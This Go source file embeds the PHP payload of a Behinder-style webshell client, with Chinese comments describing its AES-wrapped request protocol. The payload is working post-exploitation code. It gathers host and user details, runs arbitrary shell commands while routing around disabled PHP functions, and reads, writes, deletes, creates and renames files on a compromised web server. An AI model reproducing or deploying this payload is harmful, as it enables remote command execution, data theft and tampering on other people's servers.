package payload

// PHP 载荷源码。
//
// 冰蝎的 PHP 马只做三件事：解出请求体、按 `|` 切开、`eval($arr[1])`。所以
// 「载荷」就是我们自己的一段 PHP 代码，参数以 base64 内嵌在源码里——这一点
// 与哥斯拉引擎的 payload/shell.go 完全同构，只是外层封装换成了冰蝎的
// AES-128-CBC(零 IV) + base64。
//
// 约定（与 Go 侧 Parse 对称）：
//
//	参数块  每行 key:base64(rawValue)，text 字段就是 UTF-8 字节
//	响应块  两行 status:base64 / msg:base64，msg 里放原始结果字节
const phpShell = `@error_reporting(0);@set_time_limit(0);@ini_set('max_execution_time','0');
$GLOBALS['bhk'] = isset($_SESSION['k']) ? $_SESSION['k'] : '__KEY__';
function bh_par($s){$r=array();foreach(explode("\n",$s) as $l){if($l==='')continue;$i=strpos($l,':');if($i===false)continue;$r[substr($l,0,$i)]=base64_decode(substr($l,$i+1));}return $r;}
function bh_xor($d,$k){$o='';$n=strlen($d);for($i=0;$i<$n;$i++){$o.=chr(ord($d[$i])^ord($k[($i+1)&15]));}return $o;}
function bh_enc($d){$k=$GLOBALS['bhk'];if(function_exists('openssl_encrypt')){$c=openssl_encrypt($d,'aes-128-cbc',$k,OPENSSL_RAW_DATA,str_repeat(chr(0),16));return base64_encode($c);}return base64_encode(bh_xor($d,$k));}
function bh_ret($st,$msg){echo bh_enc("status:".base64_encode($st)."\nmsg:".base64_encode($msg));}
function bh_iswin(){return strtoupper(substr(PHP_OS,0,3))==='WIN';}
function bh_p($s){if($s===''||!bh_iswin()||!function_exists('mb_convert_encoding')){return $s;}if(!preg_match('/[\x80-\xff]/',$s)){return $s;}$g=@mb_convert_encoding($s,'GBK','UTF-8');return $g===false?$s:$g;}
function bh_sep($p){$p=rtrim($p,'/\\');if($p===''){return bh_iswin()?'':'/';}return $p.(bh_iswin()?'\\':'/');}
function bh_one($name,$f,$d){$sz=@filesize($f);$sz=$sz===false?0:$sz;$tm=@filemtime($f);$tm=$tm===false?0:$tm;$pm=@substr(sprintf('%o',@fileperms($f)),-4);return base64_encode($name).'|'.$sz.'|'.($d?1:0).'|'.base64_encode(date('Y-m-d H:i:s',$tm)).'|'.base64_encode($pm);}

$P = bh_par(base64_decode('__PARAMS__'));
$act = isset($P['act']) ? $P['act'] : '';
$path = isset($P['path']) ? bh_p($P['path']) : '';

if ($act === 'info') {
    $user = @get_current_user();
    if (!$user && getenv('USERNAME')) { $user = getenv('USERNAME'); }
    if (!$user && getenv('USER')) { $user = getenv('USER'); }
    $root = isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : getcwd();
    $ip = isset($_SERVER['SERVER_ADDR']) ? $_SERVER['SERVER_ADDR'] : '';
    $sw = isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : '';
    $out  = "OsInfo:".base64_encode(PHP_OS)."\n";
    $out .= "ProcessArch:".base64_encode(PHP_INT_SIZE==8?'64':'32')."\n";
    $out .= "CurrentUser:".base64_encode($user)."\n";
    $out .= "CurrentDir:".base64_encode(getcwd())."\n";
    $out .= "FileRoot:".base64_encode($root)."\n";
    $out .= "LocalIp:".base64_encode($ip)."\n";
    $out .= "ServerSoftware:".base64_encode($sw)."\n";
    $out .= "Hostname:".base64_encode(@gethostname());
    bh_ret('success', $out);
    return;
}

if ($act === 'cmd') {
    $c = isset($P['cmd']) ? $P['cmd'] : '';
    if (bh_iswin()) { $c .= ' 2>&1'; }
    $bad = @ini_get('disable_functions');
    $banned = $bad ? preg_split('/[, ]+/', $bad) : array();
    $o = '';
    $done = false;
    foreach (array('system','passthru','shell_exec','exec') as $fn) {
        if ($done || !function_exists($fn) || in_array($fn, $banned)) { continue; }
        if ($fn === 'system' || $fn === 'passthru') {
            ob_start(); call_user_func($fn, $c); $o = ob_get_clean(); $done = true;
        } elseif ($fn === 'shell_exec') {
            $o = (string)call_user_func($fn, $c); $done = true;
        } else {
            $lines = array(); @exec($c, $lines); $o = join("\n", $lines); $done = true;
        }
    }
    if (!$done) { bh_ret('fail', 'system/passthru/shell_exec/exec 均不可用'); return; }
    bh_ret('success', $o);
    return;
}

if ($act === 'ls') {
    if ($path === '') { $path = getcwd(); }
    if (!@is_dir($path)) { bh_ret('fail', '目录不存在: '.$path); return; }
    $names = @scandir($path);
    if ($names === false) { bh_ret('fail', '无法读取目录（权限？）: '.$path); return; }
    $out = array();
    foreach ($names as $n) {
        if ($n === '.' || $n === '..') { continue; }
        $f = bh_sep($path).$n;
        $out[] = bh_one($n, $f, @is_dir($f));
    }
    bh_ret('success', implode("\n", $out));
    return;
}

if ($act === 'size') {
    if (!@file_exists($path)) { bh_ret('fail', '文件不存在: '.$path); return; }
    bh_ret('success', (string)@filesize($path));
    return;
}

if ($act === 'read') {
    $off = isset($P['off']) ? (int)$P['off'] : 0;
    $n = isset($P['n']) ? (int)$P['n'] : 0;
    if (!@file_exists($path)) { bh_ret('fail', '文件不存在: '.$path); return; }
    $f = @fopen($path, 'rb');
    if (!$f) { bh_ret('fail', '打开失败: '.$path); return; }
    @fseek($f, $off);
    if ($n > 0) { $d = @fread($f, $n); } else { $d = ''; while (!feof($f)) { $d .= @fread($f, 65536); } }
    @fclose($f);
    bh_ret('success', $d === false ? '' : $d);
    return;
}

if ($act === 'write') {
    $off = isset($P['off']) ? (int)$P['off'] : 0;
    $d = isset($P['data']) ? $P['data'] : '';
    if (!@file_exists($path)) { @touch($path); }
    $f = @fopen($path, 'c+b');
    if (!$f) { bh_ret('fail', '打开失败: '.$path); return; }
    @fseek($f, $off);
    $n = @fwrite($f, $d);
    @fflush($f);
    @fclose($f);
    bh_ret('success', (string)$n);
    return;
}

if ($act === 'rm') {
    if (@is_dir($path)) { $ok = @rmdir($path); } else { $ok = @unlink($path); }
    if (!$ok) { bh_ret('fail', '删除失败: '.$path); return; }
    bh_ret('success', 'ok');
    return;
}

if ($act === 'mkdir') {
    if (@is_dir($path)) { bh_ret('fail', '目录已存在: '.$path); return; }
    if (!@mkdir($path, 0777, true)) { bh_ret('fail', '创建失败: '.$path); return; }
    bh_ret('success', 'ok');
    return;
}

if ($act === 'mv') {
    $to = isset($P['to']) ? bh_p($P['to']) : '';
    if (!@rename($path, $to)) { bh_ret('fail', '重命名失败: '.$path.' -> '.$to); return; }
    bh_ret('success', 'ok');
    return;
}

bh_ret('fail', '未知动作: '.$act);
`
